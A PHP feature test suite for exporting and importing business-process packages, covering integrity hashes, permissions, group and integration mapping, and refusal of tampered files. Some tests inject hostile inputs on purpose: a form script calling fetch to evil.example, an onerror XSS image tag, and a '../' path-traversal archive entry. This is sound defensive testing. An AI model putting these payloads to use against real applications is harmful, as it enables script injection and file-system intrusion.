<?php

namespace Tests\Feature;

use App\Flow\FlowBlueprint;
use App\Forms\FormioBuilder as F;
use App\Models\AuditEvent;
use App\Models\BpmGroup;
use App\Models\EngineCommand;
use App\Models\FormSchemaVersion;
use App\Models\ProcessCatalog;
use App\Models\ProcessDefinitionVersion;
use App\Models\ProcessStageVersion as S;
use App\Notifications\NotificationTemplate;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\UploadedFile;
use Tests\Support\FakeFlowable;
use Tests\TestCase;
use ZipArchive;

/** N06: pacote .bpmpkg (exportar, conferir, importar como rascunho). A importação nunca publica. */
class ProcessPackageTest extends TestCase
{
    use RefreshDatabase;

    protected function setUp(): void
    {
        parent::setUp();
        $this->seedIdentity();
        FakeFlowable::install();
        FlowBlueprint::create([
            'key' => 'compra', 'name' => 'Compra', 'category' => 'Compras', 'prefix' => 'CMP', 'settings' => ['targetDurationDays' => 10],
            'stages' => [
                ['key' => 'inicio', 'name' => 'Início', 'type' => S::START],
                ['key' => 'abertura', 'name' => 'Abertura', 'type' => S::USER_TASK, 'lane' => 'CQ', 'config' => ['slaDays' => 2, 'notifyAssignee' => ['enabled' => true, 'subject' => NotificationTemplate::DEFAULT_SUBJECT, 'body' => NotificationTemplate::DEFAULT_BODY]],
                    'form' => ['components' => [F::text('item', 'Item', ['required' => true]), F::datagrid('acoes', 'Plano de ação', [F::text('acao', 'Ação')])]]],
                ['key' => 'analise', 'name' => 'Análise', 'type' => S::USER_TASK, 'lane' => 'GEF', 'config' => ['notifyOnComplete' => ['SUP']], 'form' => ['components' => [F::yesNo('ok', 'OK?', ['required' => true])]]],
                ['key' => 'fim', 'name' => 'Fim', 'type' => S::END],
            ],
            'transitions' => [['inicio', 'abertura'], ['abertura', 'analise'], ['analise', 'fim']],
        ], $this->dev('designer'), publish: true);
        $this->drainOutbox();
    }

    private function export(string $as = 'designer', int $version = 1)
    {
        return $this->as($as)->get('/api/v1/definitions/compra/versions/'.$version.'/package');
    }

    public function test_import_unknown_area_uses_others_and_explicit_existing_area_is_preserved(): void
    {
        $bytes = $this->export()->getContent();
        $this->apply($bytes, ['mode' => 'new_flow', 'key' => 'area_legada', 'category' => 'Geral'])
            ->assertCreated()->assertJsonPath('flow.category', 'Outros');
        $this->assertSame('Outros', ProcessCatalog::where('key', 'area_legada')->firstOrFail()->category);
        $this->apply($bytes, ['mode' => 'new_flow', 'key' => 'area_escolhida', 'category' => 'Financeiro'])
            ->assertCreated()->assertJsonPath('flow.category', 'Financeiro');
    }

    /** @return array<string,string> nome → conteúdo */
    private function entries(string $bytes): array
    {
        $path = tempnam(sys_get_temp_dir(), 'pk');
        file_put_contents($path, $bytes);
        $zip = new ZipArchive;
        $zip->open($path);
        $out = [];
        for ($i = 0; $i < $zip->numFiles; $i++) {
            $out[$zip->getNameIndex($i)] = (string) $zip->getFromIndex($i);
        }
        $zip->close();
        @unlink($path);

        return $out;
    }

    /** Remonta o ZIP depois de $mutate; com $rehash o manifesto acompanha (pacote bem formado de outro ambiente). */
    private function repack(string $bytes, callable $mutate, bool $rehash = true): UploadedFile
    {
        $entries = $this->entries($bytes);
        $entries = $mutate($entries) ?? $entries;
        if ($rehash) {
            $manifest = json_decode($entries['manifest.json'], true);
            $hashes = [];
            foreach ($entries as $name => $content) {
                if ($name !== 'manifest.json') {
                    $hashes[$name] = hash('sha256', $content);
                }
            }
            $manifest['files'] = $hashes;
            ksort($hashes);
            $manifest['hash'] = hash('sha256', json_encode($hashes, JSON_UNESCAPED_SLASHES));
            $entries['manifest.json'] = json_encode($manifest);
        }
        $path = tempnam(sys_get_temp_dir(), 'pk');
        $zip = new ZipArchive;
        $zip->open($path, ZipArchive::OVERWRITE);
        foreach ($entries as $name => $content) {
            $zip->addFromString($name, $content);
        }
        $zip->close();

        return new UploadedFile($path, 'pacote.bpmpkg', 'application/zip', null, true);
    }

    private function upload(UploadedFile|string $file, string $as = 'designer')
    {
        $file = is_string($file) ? new UploadedFile($this->tmp($file), 'pacote.bpmpkg', 'application/zip', null, true) : $file;

        return $this->as($as)->post('/api/v1/flows/import/preview', ['file' => $file], ['Accept' => 'application/json']);
    }

    private function apply(UploadedFile|string $file, array $target, array $resolutions = [], string $as = 'designer', array $extra = [])
    {
        $file = is_string($file) ? new UploadedFile($this->tmp($file), 'pacote.bpmpkg', 'application/zip', null, true) : $file;

        return $this->as($as)->post('/api/v1/flows/import/apply', ['file' => $file, 'target' => json_encode($target), 'resolutions' => json_encode($resolutions)] + $extra, ['Accept' => 'application/json']);
    }

    private function tmp(string $bytes): string
    {
        $path = tempnam(sys_get_temp_dir(), 'pk');
        file_put_contents($path, $bytes);

        return $path;
    }

    public function test_export_carries_the_flow_with_integrity_and_nothing_secret(): void
    {
        $res = $this->export()->assertOk()->assertHeader('Content-Type', 'application/zip');
        $this->assertStringContainsString('compra-v1.bpmpkg', (string) $res->headers->get('Content-Disposition'));
        $entries = $this->entries($res->getContent());
        $manifest = json_decode($entries['manifest.json'], true);

        $this->assertSame(1, $manifest['format']);
        $this->assertSame('compra', $manifest['flow']['key']);
        $this->assertSame(['stages' => 4, 'forms' => 2, 'notifications' => 1, 'scenarios' => 0], $manifest['counts']);
        $this->assertSame('Diego Designer', $manifest['author']['name']);
        $this->assertCount(7, $manifest['files']);
        $this->assertSame(['CQ', 'GEF', 'SUP'], collect(json_decode($entries['groups.json'], true))->pluck('key')->sort()->values()->all());
        $this->assertArrayNotHasKey('members', json_decode($entries['groups.json'], true)[0]);
        $this->assertArrayHasKey('forms/f_abertura.json', $entries);
        $flow = json_decode($entries['flow.json'], true);
        $this->assertArrayNotHasKey('notifyAssignee', $flow['stages'][1]['config'], 'o texto de notificação vai em notifications.json');
        $this->assertSame(NotificationTemplate::DEFAULT_SUBJECT, json_decode($entries['notifications.json'], true)[0]['subject']);
        foreach ($entries as $content) {
            $this->assertDoesNotMatchRegularExpression('/password|secret|token|https?:\/\//i', $content);
        }
        $event = AuditEvent::where('action', 'flow.package_exported')->firstOrFail();
        $this->assertSame($manifest['hash'], $event->data['hash']);
    }

    public function test_only_who_reads_definitions_exports_and_only_designers_import(): void
    {
        $this->export('cq')->assertForbidden();
        $this->export('auditor')->assertOk();
        $bytes = $this->export()->getContent();
        $this->upload($bytes, 'auditor')->assertForbidden()->assertJsonPath('code', 'package_import_forbidden')
            ->assertJsonPath('detail', 'Importar pacotes exige permissão de designer. Peça a quem administra o BPM.');
        $this->apply($bytes, ['mode' => 'new_flow', 'key' => 'outra'], [], 'cq')->assertForbidden();
    }

    public function test_round_trip_in_the_same_environment_keeps_form_hashes_and_never_publishes(): void
    {
        $bytes = $this->export()->getContent();
        $preview = $this->upload($bytes)->assertOk();
        $preview->assertJsonPath('package.integrity', 'ok')->assertJsonPath('counts.stages', 4)->assertJsonPath('destination.flowExists', true)
            ->assertJsonPath('destination.defaultMode', 'new_version')->assertJsonPath('destination.nextVersion', 2)->assertJsonPath('pendingCount', 0)
            ->assertJsonPath('notIncluded.0', 'Membros dos grupos');
        $this->assertSame(1, ProcessDefinitionVersion::count(), 'a conferência não grava nada');

        $res = $this->apply($bytes, ['mode' => 'new_version'], [], extra: ['sessionId' => 'aba-import-0001', 'expectedHash' => $preview->json('package.hash')])->assertCreated();
        $res->assertJsonPath('mode', 'new_version')->assertJsonPath('version.version', 2)->assertJsonPath('validation.errors', 0)->assertJsonPath('pending.groups', []);
        $v2 = ProcessDefinitionVersion::where('version', 2)->firstOrFail();
        $this->assertSame('draft', $v2->status);
        $this->assertNull($v2->engine_definition_id);
        $this->assertSame(0, EngineCommand::where('definition_version_id', $v2->id)->count(), 'importar nunca publica nem implanta');
        $this->assertSame(10, $v2->settings['targetDurationDays']);

        $hashes = fn (ProcessDefinitionVersion $v) => FormSchemaVersion::where('definition_version_id', $v->id)->orderBy('form_key')->pluck('hash', 'form_key')->all();
        $this->assertSame($hashes(ProcessDefinitionVersion::where('version', 1)->firstOrFail()), $hashes($v2), 'ida e volta não altera o hash dos formulários');
        $stage = S::where('definition_version_id', $v2->id)->where('stage_key', 'abertura')->firstOrFail();
        $this->assertSame(NotificationTemplate::DEFAULT_SUBJECT, $stage->config['notifyAssignee']['subject']);
        $this->assertSame(['SUP'], S::where('definition_version_id', $v2->id)->where('stage_key', 'analise')->firstOrFail()->config['notifyOnComplete']);
        $this->assertNotNull($res->json('edit'), 'com sessionId o rascunho já sai com a edição');
        $audit = AuditEvent::where('action', 'flow.package_imported')->firstOrFail();
        $this->assertSame($preview->json('package.hash'), $audit->data['hash']);
    }

    public function test_an_open_draft_blocks_a_new_version_but_a_new_flow_still_works(): void
    {
        $bytes = $this->export()->getContent();
        $this->apply($bytes, ['mode' => 'new_version'])->assertCreated();
        $this->upload($bytes)->assertOk()->assertJsonPath('destination.hasDraft', true)->assertJsonPath('destination.defaultMode', 'new_flow')
            ->assertJsonPath('destination.suggestedKey', 'compra_2');
        $this->apply($bytes, ['mode' => 'new_version'])->assertStatus(409)->assertJsonPath('code', 'draft_exists');
        $this->apply($bytes, ['mode' => 'new_flow', 'key' => 'compra'])->assertStatus(409)->assertJsonPath('code', 'duplicate_key');
        $this->apply($bytes, ['mode' => 'new_flow', 'key' => 'compra_2', 'name' => 'Compra de materiais', 'prefix' => 'CMT'])->assertCreated()->assertJsonPath('flow.key', 'compra_2');
        $this->assertSame('CMT', ProcessCatalog::where('key', 'compra_2')->firstOrFail()->instance_prefix);
        $this->apply($bytes, ['mode' => 'new_flow', 'key' => 'Chave Inválida'])->assertStatus(422);
    }

    public function test_missing_groups_are_listed_and_resolved_by_creating_mapping_or_leaving_pending(): void
    {
        $bytes = $this->export()->getContent();
        BpmGroup::where('key', 'GEF')->delete();
        BpmGroup::where('key', 'SUP')->delete();

        $preview = $this->upload($bytes)->assertOk();
        $missing = collect($preview->json('groups.missing'))->keyBy('key');
        $this->assertSame(['GEF', 'SUP'], $missing->keys()->sort()->values()->all());
        $this->assertSame(1, $missing['GEF']['usedIn']);
        $this->assertSame(['create_empty', 'map', 'pending'], $missing['GEF']['options']);
        $this->assertSame(['CQ'], collect($preview->json('groups.present'))->pluck('key')->all());
        $this->assertSame(2, $preview->json('pendingCount'));

        $res = $this->apply($bytes, ['mode' => 'new_flow', 'key' => 'compra_b'], ['groups' => ['GEF' => ['action' => 'create_empty'], 'SUP' => ['action' => 'map', 'to' => 'CQ']]])->assertCreated();
        $res->assertJsonPath('created.groups', 1)->assertJsonPath('validation.errors', 0);
        $this->assertTrue(BpmGroup::where('key', 'GEF')->where('name', 'GEF')->exists());
        $this->assertNull(BpmGroup::where('key', 'GEF')->first()->email, 'grupo criado vazio, sem e-mail nem membros');
        $analise = S::whereHas('definitionVersion.catalog', fn ($q) => $q->where('key', 'compra_b'))->where('stage_key', 'analise')->firstOrFail();
        $this->assertSame(['CQ'], $analise->config['notifyOnComplete'], 'o grupo mapeado troca a chave');

        BpmGroup::where('key', 'GEF')->delete();
        $pending = $this->apply($bytes, ['mode' => 'new_flow', 'key' => 'compra_c'], ['groups' => ['GEF' => ['action' => 'pending'], 'SUP' => ['action' => 'create_empty']]])->assertCreated();
        $this->assertSame(['GEF'], collect($pending->json('pending.groups'))->pluck('key')->all());
        $this->assertGreaterThan(0, $pending->json('validation.errors'), 'a validação acusa a pendência');

        $this->apply($bytes, ['mode' => 'new_flow', 'key' => 'compra_d'], ['groups' => ['GEF' => ['action' => 'map', 'to' => 'NAOEXISTE']]])->assertStatus(422);
        $this->apply($bytes, ['mode' => 'new_flow', 'key' => 'compra_d'], ['groups' => ['GEF' => ['action' => 'inventar']]])->assertStatus(422);
    }

    public function test_missing_integration_operations_are_listed_with_candidates_and_can_be_mapped_or_left_pending(): void
    {
        $file = $this->repack($this->export()->getContent(), function (array $e) {
            $form = json_decode($e['forms/f_abertura.json'], true);
            $form['schema']['components'][] = ['type' => 'axlookup', 'key' => 'cnpj', 'label' => 'CNPJ', 'input' => true, 'lookupSource' => 'map:fornecedorPorCnpj', 'fillMap' => [['from' => 'supplierName', 'to' => 'item']]];
            $e['forms/f_abertura.json'] = json_encode($form);
            $e['integrations.json'] = json_encode([['operation' => 'map:fornecedorPorCnpj', 'kind' => 'lookup', 'label' => 'Fornecedor por CNPJ', 'inputs' => ['value'], 'outputs' => ['supplierName']]]);

            return $e;
        });
        $bytes = file_get_contents($file->getRealPath());
        $preview = $this->upload($bytes)->assertOk();
        $op = $preview->json('operations.missing.0');
        $this->assertSame('map:fornecedorPorCnpj', $op['operation']);
        $this->assertSame('lookup', $op['kind']);
        $this->assertSame(['inputs' => ['value'], 'outputs' => ['supplierName']], $op['expects']);
        $this->assertSame(['map', 'pending'], $op['options']);
        $this->assertTrue(collect($op['candidates'])->firstWhere('operation', 'supplier')['matches'], 'o destino que oferece as saídas esperadas bate com o contrato');
        $this->assertFalse(collect($op['candidates'])->firstWhere('operation', 'tpr')['matches']);

        $pending = $this->apply($bytes, ['mode' => 'new_flow', 'key' => 'compra_e'])->assertCreated();
        $this->assertSame(['map:fornecedorPorCnpj'], collect($pending->json('pending.operations'))->pluck('operation')->all());
        $this->assertGreaterThan(0, $pending->json('validation.errors'));
        $form = FormSchemaVersion::whereHas('definitionVersion.catalog', fn ($q) => $q->where('key', 'compra_e'))->where('form_key', 'f_abertura')->firstOrFail();
        $this->assertSame('map:fornecedorPorCnpj', collect($form->schema['components'])->firstWhere('key', 'cnpj')['lookupSource'], 'pendente mantém a referência original');

        $mapped = $this->apply($bytes, ['mode' => 'new_flow', 'key' => 'compra_f'], ['operations' => ['map:fornecedorPorCnpj' => ['action' => 'map', 'to' => 'supplier']]])->assertCreated();
        $this->assertSame([], $mapped->json('pending.operations'));
        $form = FormSchemaVersion::whereHas('definitionVersion.catalog', fn ($q) => $q->where('key', 'compra_f'))->where('form_key', 'f_abertura')->firstOrFail();
        $this->assertSame('supplier', collect($form->schema['components'])->firstWhere('key', 'cnpj')['lookupSource']);
        $this->apply($bytes, ['mode' => 'new_flow', 'key' => 'compra_g'], ['operations' => ['map:fornecedorPorCnpj' => ['action' => 'map', 'to' => 'inexistente']]])->assertStatus(422);
    }

    public function test_every_form_goes_through_the_sanitizer(): void
    {
        $file = $this->repack($this->export()->getContent(), function (array $e) {
            $form = json_decode($e['forms/f_abertura.json'], true);
            $form['schema']['components'][0]['calculateValue'] = 'value = fetch("http://evil.example")';
            $form['schema']['components'][0]['label'] = '<img src=x onerror=alert(1)>Item';
            $e['forms/f_abertura.json'] = json_encode($form);

            return $e;
        });
        $this->apply(file_get_contents($file->getRealPath()), ['mode' => 'new_flow', 'key' => 'compra_h'])->assertCreated();
        $form = FormSchemaVersion::whereHas('definitionVersion.catalog', fn ($q) => $q->where('key', 'compra_h'))->where('form_key', 'f_abertura')->firstOrFail();
        $json = json_encode($form->schema);
        $this->assertStringNotContainsString('evil.example', $json);
        $this->assertStringNotContainsString('onerror', $json);
        $this->assertStringNotContainsString('calculateValue', $json);
    }

    public function test_a_form_that_the_sanitizer_refuses_refuses_the_whole_package(): void
    {
        $file = $this->repack($this->export()->getContent(), function (array $e) {
            $form = json_decode($e['forms/f_abertura.json'], true);
            $form['schema']['components'][] = ['type' => 'tabs', 'key' => 'abas', 'label' => 'Abas', 'input' => false];
            $e['forms/f_abertura.json'] = json_encode($form);

            return $e;
        });
        $this->upload(file_get_contents($file->getRealPath()))->assertStatus(422)->assertJsonPath('code', 'package_form_invalid');
        $this->assertSame(1, ProcessCatalog::count());
    }

    public function test_refusals_carry_the_approved_reasons_and_create_nothing(): void
    {
        $bytes = $this->export()->getContent();
        // arquivo alterado depois de exportado (o hash não acompanha)
        $tampered = $this->repack($bytes, function (array $e) {
            $e['flow.json'] = str_replace('Abertura', 'Aberturaa', $e['flow.json']);

            return $e;
        }, rehash: false);
        $this->upload(file_get_contents($tampered->getRealPath()))->assertStatus(422)->assertJsonPath('code', 'package_tampered')
            ->assertJsonPath('detail', 'A verificação de integridade falhou, então o conteúdo não é confiável. Exporte o pacote de novo no ambiente de origem e envie o arquivo novo.');
        // arquivo a mais no ZIP também é recusado
        $extra = $this->repack($bytes, fn (array $e) => $e + ['extra.json' => '{}'], rehash: false);
        $this->upload(file_get_contents($extra->getRealPath()))->assertStatus(422)->assertJsonPath('code', 'package_invalid');
        // formato mais novo
        $newer = $this->repack($bytes, function (array $e) {
            $m = json_decode($e['manifest.json'], true);
            $m['format'] = 2;
            $e['manifest.json'] = json_encode($m);

            return $e;
        }, rehash: false);
        $this->upload(file_get_contents($newer->getRealPath()))->assertStatus(422)->assertJsonPath('code', 'package_too_new')
            ->assertJsonPath('detail', 'Este pacote foi gerado por uma versão mais nova do BPM (formato 2). Atualize este ambiente ou exporte o pacote de uma versão compatível.');
        // arquivo que não é pacote
        $this->upload('isto não é um zip')->assertStatus(422)->assertJsonPath('code', 'package_invalid')
            ->assertJsonPath('detail', 'Este arquivo não é um pacote do BPM. Use um arquivo .bpmpkg exportado pelo botão “Exportar pacote”.');
        $noManifest = $this->repack($bytes, function (array $e) {
            unset($e['manifest.json']);

            return $e;
        }, rehash: false);
        $this->upload(file_get_contents($noManifest->getRealPath()))->assertStatus(422)->assertJsonPath('code', 'package_invalid');
        // nome de arquivo fora da lista (travessia de diretório)
        $traversal = $this->repack($bytes, fn (array $e) => $e + ['../fora.json' => '{}'], rehash: false);
        $this->upload(file_get_contents($traversal->getRealPath()))->assertStatus(422)->assertJsonPath('code', 'package_invalid');
        // acima do tamanho
        config(['bpm.packages.max_bytes' => 100]);
        $this->upload($bytes)->assertStatus(413)->assertJsonPath('code', 'package_too_large');
        config(['bpm.packages.max_bytes' => 20 * 1024 * 1024]);
        // conteúdo bem formado (hash confere) mas fora da estrutura
        $broken = $this->repack($bytes, function (array $e) {
            $e['flow.json'] = json_encode(['stages' => [], 'transitions' => []]);

            return $e;
        });
        $this->upload(file_get_contents($broken->getRealPath()))->assertStatus(422)->assertJsonPath('code', 'package_invalid');

        $this->assertSame(1, ProcessCatalog::count());
        $this->assertSame(0, AuditEvent::where('action', 'flow.package_imported')->count());
    }

    public function test_a_corrupted_zip_is_refused_never_a_server_error(): void
    {
        $bytes = $this->export()->getContent();
        $recused = 0;
        foreach ([40, 120, (int) (strlen($bytes) / 3), (int) (strlen($bytes) / 2), strlen($bytes) - 60] as $offset) {
            $broken = $bytes;
            $broken[$offset] = chr(ord($broken[$offset]) ^ 0xFF);
            $res = $this->upload($broken);
            $this->assertContains($res->getStatusCode(), [200, 422], 'byte trocado em '.$offset.' nunca vira 500');
            if ($res->getStatusCode() === 422) {
                $this->assertContains($res->json('code'), ['package_tampered', 'package_invalid']);
                $recused++;
            }
        }
        $this->assertGreaterThan(0, $recused);
        $this->upload(substr($bytes, 0, (int) (strlen($bytes) / 2)))->assertStatus(422);
    }

    public function test_apply_refuses_a_file_other_than_the_one_that_was_checked(): void
    {
        $bytes = $this->export()->getContent();
        $this->apply($bytes, ['mode' => 'new_flow', 'key' => 'compra_i'], [], extra: ['expectedHash' => str_repeat('a', 64)])->assertStatus(409)->assertJsonPath('code', 'package_changed');
    }
}
